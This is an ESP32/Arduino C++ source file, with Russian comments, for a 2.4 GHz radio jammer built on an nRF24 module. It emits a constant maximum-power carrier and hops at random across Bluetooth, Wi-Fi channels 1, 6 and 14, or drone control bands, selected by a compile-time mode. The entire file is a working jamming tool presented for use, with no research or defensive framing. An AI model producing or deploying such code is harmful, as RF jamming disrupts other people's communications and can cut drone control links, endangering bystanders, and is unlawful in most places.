#include <SPI.h>
#include "RF24.h"
#include "esp_bt.h"
#include "esp_wifi.h"

// ===== ПИНЫ nRF24 =====
#define NRF_CE   7
#define NRF_CSN  11
#define NRF_SCK  4
#define NRF_MISO 5
#define NRF_MOSI 6

// ===== SPI и радио =====
SPIClass spiBus(FSPI);
RF24 radio(NRF_CE, NRF_CSN, 16000000);

// ===== Режим глушения =====
// 0 = BT (каналы 0-80)
// 1 = Drone (каналы 0-125)
// 2 = WiFi (каналы 1, 6, 14)
// 3 = Multi (каналы 40-80)
#define JAM_MODE 0

void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("Booting...");

  // Отключаем встроенные BT и WiFi, чтобы не мешали
  esp_bt_controller_deinit();
  esp_wifi_stop();
  esp_wifi_deinit();

  // Инициализация SPI и радио
  spiBus.begin(NRF_SCK, NRF_MISO, NRF_MOSI);
  delay(200);

  if (!radio.begin(&spiBus)) {
    Serial.println("Radio: FAIL");
    while (true) { delay(1000); }  // если радио не найдено — стоп
  }

  Serial.println("Radio: OK");
  radio.setAutoAck(false);
  radio.stopListening();
  radio.setRetries(0, 0);
  radio.setPALevel(RF24_PA_MAX, true);
  radio.setDataRate(RF24_2MBPS);
  radio.setCRCLength(RF24_CRC_DISABLED);
  radio.printPrettyDetails();

  // Включаем несущую — глушение начинается сразу
  radio.startConstCarrier(RF24_PA_MAX, 45);
  Serial.println("Jamming started");
}

void loop() {
  // Бесконечное глушение, пока есть питание
  switch (JAM_MODE) {
    case 0:  // BT
      radio.setChannel(random(81));
      break;
    case 1:  // Drone
      radio.setChannel(random(126));
      break;
    case 2:  // WiFi
      {
        int numbers[] = { 1, 6, 14 };
        radio.setChannel(numbers[random(3)]);
      }
      break;
    case 3:  // Multi
      radio.setChannel(random(40, 81));
      break;
  }
  delayMicroseconds(random(60));
}
